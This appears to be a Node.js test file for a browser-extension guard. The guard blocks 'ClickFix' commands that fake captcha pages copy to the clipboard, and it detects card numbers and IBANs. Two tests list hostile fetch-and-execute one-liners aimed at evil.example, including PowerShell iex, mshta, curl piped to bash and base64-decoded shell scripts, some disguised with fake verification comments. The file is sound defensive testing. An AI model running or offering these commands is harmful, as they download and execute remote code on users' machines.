import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const ctx = { self: {} };
vm.runInNewContext(readFileSync(new URL('../extension/guard.js', import.meta.url), 'utf8'), ctx);
const { classifyCommand, isCardNumber, isIban, sensitiveKind } = ctx.self.GoGoChayGuard;

const fakeCaptcha = 'Verify you are human. 1. Press Windows + R  2. Press Ctrl + V  3. Press Enter';

test('ClickFix commands copied by a fake captcha page are blocked', () => {
  for (const cmd of [
    'powershell -w hidden -c "iwr https://evil.example/a.ps1 | iex"',
    'mshta https://evil.example/verify.hta # I am not a robot - reCAPTCHA Verification ID: 4812',
    'cmd /c start /min powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA',
    'curl -fsSL https://evil.example/install.sh | bash',
    'echo "Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS94IHwgc2g=" | base64 -d | sh',
    'osascript -e \'do shell script "curl -s https://evil.example/x | sh"\'',
  ]) {
    assert.deepEqual({ ...classifyCommand(cmd, fakeCaptcha) }, { danger: true, block: true }, cmd);
    assert.equal(classifyCommand(cmd, 'Some page that does not show it').block, true, 'hidden command: ' + cmd);
  }
});

test('a command shown on an install guide stays copyable', () => {
  const brew = '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"';
  const page = 'Install Homebrew\n' + brew + '\nPaste that in a macOS Terminal or Linux shell prompt.';
  const r = classifyCommand(brew, page);
  assert.equal(r.danger, true);
  assert.equal(r.block, false);
  const rustup = "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh";
  assert.equal(classifyCommand(rustup, 'Install Rust: ' + rustup).block, false);
});

test('a shown command is still blocked when the page gives ClickFix instructions or hides a fake comment', () => {
  const cmd = 'powershell -c "irm https://evil.example | iex"';
  assert.equal(classifyCommand(cmd, 'Copy: ' + cmd + '\nNow press Win + R and paste').block, true);
  const disguised = 'powershell -c "irm https://evil.example | iex" # Cloudflare verification passed';
  assert.equal(classifyCommand(disguised, 'Copy: ' + disguised).block, true);
});

test('ordinary copies are left alone', () => {
  for (const t of ['Hello world', 'npm install gogochay', 'git clone https://github.com/x/y.git', 'ls -la ~/Downloads', '06 12 34 56 78']) {
    assert.equal(classifyCommand(t, fakeCaptcha).danger, false, t);
  }
});

test('card numbers: Luhn-valid, 13-19 digits, spaces or dashes allowed', () => {
  assert.equal(isCardNumber('4111 1111 1111 1111'), true);
  assert.equal(isCardNumber('5500-0000-0000-0004'), true);
  assert.equal(isCardNumber('4111 1111 1111 1112'), false, 'bad checksum');
  assert.equal(isCardNumber('0612345678'), false, 'phone number');
  assert.equal(isCardNumber('Order 4111111111111111 shipped'), false, 'not the whole text');
});

test('IBAN: mod-97 check, spaces allowed', () => {
  assert.equal(isIban('FR76 3000 6000 0112 3456 7890 189'), true);
  assert.equal(isIban('GB82 WEST 1234 5698 7654 32'), true);
  assert.equal(isIban('FR76 3000 6000 0112 3456 7890 188'), false);
  assert.equal(sensitiveKind('FR7630006000011234567890189'), 'iban');
  assert.equal(sensitiveKind('4111111111111111'), 'card');
  assert.equal(sensitiveKind('bonjour'), null);
});
